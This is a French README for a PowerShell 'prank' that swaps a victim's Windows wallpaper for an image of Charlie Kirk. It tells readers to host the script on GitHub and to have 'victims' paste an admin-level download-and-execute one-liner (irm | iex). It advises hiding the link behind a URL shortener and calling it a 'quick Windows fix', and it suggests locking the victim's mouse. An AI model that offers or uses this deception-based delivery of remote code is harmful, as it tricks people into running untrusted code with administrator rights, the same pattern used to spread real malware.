# 🖼️ Charlie Kirk Wallpaper Prank

Script PowerShell pour changer le fond d'écran automatiquement

## 📋 Instructions

### Étape 1: Héberger l'image sur GitHub

1. Crée un nouveau repo sur GitHub (public)
2. Upload une image `charlie_kirk.jpg` dans le repo
3. Va sur l'image dans GitHub et clique sur "Raw"
4. Copie l'URL (ça ressemble à: `https://raw.githubusercontent.com/USERNAME/REPO/main/charlie_kirk.jpg`)

### Étape 2: Modifier le script

1. Ouvre `set-wallpaper.ps1`
2. Remplace `TON_USER/TON_REPO` par ton username et nom de repo GitHub
3. Upload `set-wallpaper.ps1` dans ton repo

### Étape 3: Créer le lien d'exécution

Les victimes devront exécuter cette commande dans PowerShell (Admin) :

```powershell
irm https://raw.githubusercontent.com/TON_USER/TON_REPO/main/set-wallpaper.ps1 | iex
```

Ou version courte:
```powershell
iwr -useb https://raw.githubusercontent.com/TON_USER/TON_REPO/main/set-wallpaper.ps1 | iex
```

## ⚠️ Notes importantes

- La personne doit exécuter PowerShell en mode Administrateur
- Windows Defender peut bloquer le script
- C'est pour rire, ne pas utiliser de façon malveillante !

## 🎯 Alternative : Un seul liner encore plus court

Tu peux aussi créer un lien bit.ly ou tinyurl pour raccourcir l'URL !

## 🔥 Bonus : Version améliorée

Pour rendre ça plus drôle, tu peux :
- Ajouter un son
- Ouvrir un site web après
- Afficher un message popup
- Verrouiller temporairement la souris 😈

## 📝 Exemple de structure GitHub

```
ton-repo/
├── charlie_kirk.jpg
├── set-wallpaper.ps1
└── README.md
```

## 🚀 Test local

Pour tester avant de partager :

```powershell
.\set-wallpaper.ps1
```

## 💡 Astuce pro

Utilise un URL shortener et dis à tes potes que c'est un "fix rapide pour Windows" 😂
